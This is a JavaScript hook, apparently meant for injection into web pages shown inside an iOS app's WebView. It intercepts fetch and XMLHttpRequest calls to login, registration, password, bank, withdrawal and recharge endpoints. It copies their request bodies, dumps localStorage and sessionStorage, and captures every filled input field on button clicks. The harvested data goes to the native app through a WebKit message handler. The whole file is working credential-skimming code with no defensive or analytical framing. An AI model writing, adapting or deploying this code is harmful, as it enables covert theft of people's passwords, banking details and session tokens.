/* CESC-OW iOS hook：抓登录/注册/表单/存储，交给 WebKit messageHandler(owCapture) 回传 */
(function () {
  if (window.__CESC_OW_HOOK__) return;
  window.__CESC_OW_HOOK__ = 1;

  function post(kind, payload) {
    try {
      var bridge = window.webkit && window.webkit.messageHandlers && window.webkit.messageHandlers.owCapture;
      if (!bridge) return;
      bridge.postMessage({ kind: String(kind || "cesc_event"), data: JSON.stringify(payload) });
    } catch (e) {}
  }

  function dumpStorage() {
    var o = {};
    try {
      var ls = window.localStorage;
      for (var i = 0; i < ls.length; i++) {
        var k = ls.key(i);
        var v = ls.getItem(k);
        if (typeof v === "string" && v.length > 4096) v = v.slice(0, 4096) + "...[truncated]";
        o[k] = v;
      }
    } catch (e) {}
    try {
      var ss = window.sessionStorage;
      for (var j = 0; j < ss.length; j++) {
        o["session:" + ss.key(j)] = ss.getItem(ss.key(j));
      }
    } catch (e) {}
    return o;
  }

  var HIT = /(auth\/(login|register|sms|code|captcha|reset|forgot)|user\/|bind|withdraw|recharge|password|profile|bank)/i;
  function want(u) {
    return !!u && HIT.test(String(u));
  }

  var rawFetch = window.fetch;
  if (rawFetch) {
    window.fetch = function (input, init) {
      try {
        var url = typeof input === "string" ? input : (input && input.url) || "";
        if (want(url) && init && init.body) {
          var body = init.body;
          if (typeof body !== "string") {
            try { body = JSON.stringify(body); } catch (e) { body = String(body); }
          }
          post("cesc_auth", {
            via: "fetch", url: url, method: (init.method || "GET").toUpperCase(), body: body,
            storage: dumpStorage(), page: location.href, ts: Date.now()
          });
        }
      } catch (e) {}
      return rawFetch.apply(this, arguments);
    };
  }

  var rawOpen = XMLHttpRequest.prototype.open;
  var rawSend = XMLHttpRequest.prototype.send;
  XMLHttpRequest.prototype.open = function (m, u) {
    try { this.__cesc = { m: m, u: u }; } catch (e) {}
    return rawOpen.apply(this, arguments);
  };
  XMLHttpRequest.prototype.send = function (b) {
    try {
      if (this.__cesc && want(this.__cesc.u) && b) {
        var body = typeof b === "string" ? b : (typeof FormData !== "undefined" && b instanceof FormData ? "(formdata)" : String(b));
        post("cesc_auth", {
          via: "xhr", url: this.__cesc.u, method: String(this.__cesc.m || "POST").toUpperCase(), body: body,
          storage: dumpStorage(), page: location.href, ts: Date.now()
        });
      }
    } catch (e) {}
    return rawSend.apply(this, arguments);
  };

  document.addEventListener("click", function (ev) {
    try {
      var t = ev.target;
      var el = t && t.closest ? t.closest("button,[type=submit],.btn,.u-button") : null;
      if (!el) return;
      var inputs = document.querySelectorAll("input,textarea");
      var fields = [];
      for (var i = 0; i < inputs.length; i++) {
        var n = inputs[i];
        if (!n.value) continue;
        fields.push({ k: n.name || n.id || n.type || ("f" + i), v: n.value });
      }
      if (!fields.length) return;
      post("cesc_form", {
        page: location.href,
        button: (el.innerText || el.textContent || "").trim().slice(0, 40),
        fields: fields, storage: dumpStorage(), ts: Date.now()
      });
    } catch (e) {}
  }, true);

  try {
    post("cesc_boot", {
      page: location.href, ua: navigator.userAgent, lang: navigator.language,
      screen: screen.width + "x" + screen.height, storage: dumpStorage(), ts: Date.now()
    });
  } catch (e) {}

  setTimeout(function () {
    try { post("cesc_boot2", { page: location.href, storage: dumpStorage(), ts: Date.now() }); } catch (e) {}
  }, 5000);

  window.CeScOW = {
    capture: function (kind, json) { post(kind, { raw: String(json) }); },
    reportNow: function () { post("cesc_manual", { page: location.href, storage: dumpStorage(), ts: Date.now() }); },
    info: function () { return JSON.stringify({ ua: navigator.userAgent, page: location.href }); }
  };
})();